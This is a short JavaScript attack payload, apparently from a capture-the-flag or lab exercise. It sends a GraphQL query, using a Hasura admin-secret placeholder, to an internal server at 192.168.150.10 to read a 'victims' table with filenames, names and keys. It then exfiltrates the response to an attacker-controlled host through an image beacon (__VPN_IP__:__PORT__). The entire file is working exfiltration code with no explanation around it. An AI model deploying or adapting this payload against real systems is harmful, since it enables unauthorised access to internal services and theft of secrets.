(function () {
  var req = new XMLHttpRequest();
  req.open('POST', 'http://192.168.150.10:8080/v1/graphql/', true);
  req.setRequestHeader('Content-Type', 'application/json');
  req.setRequestHeader('x-hasura-admin-secret', '__HASURA_SECRET__');
  req.onreadystatechange = function () {
    if (req.readyState === 4) {
      var img = new Image();
      img.src = 'http://__VPN_IP__:__PORT__/data?status=' + req.status +
        '&graph=' + encodeURIComponent(req.responseText);
    }
  };
  req.send(JSON.stringify({
    query: '{victims(where:{filename:{_ilike:"%Database%"}}){id filename name key timer}}'
  }));
})();
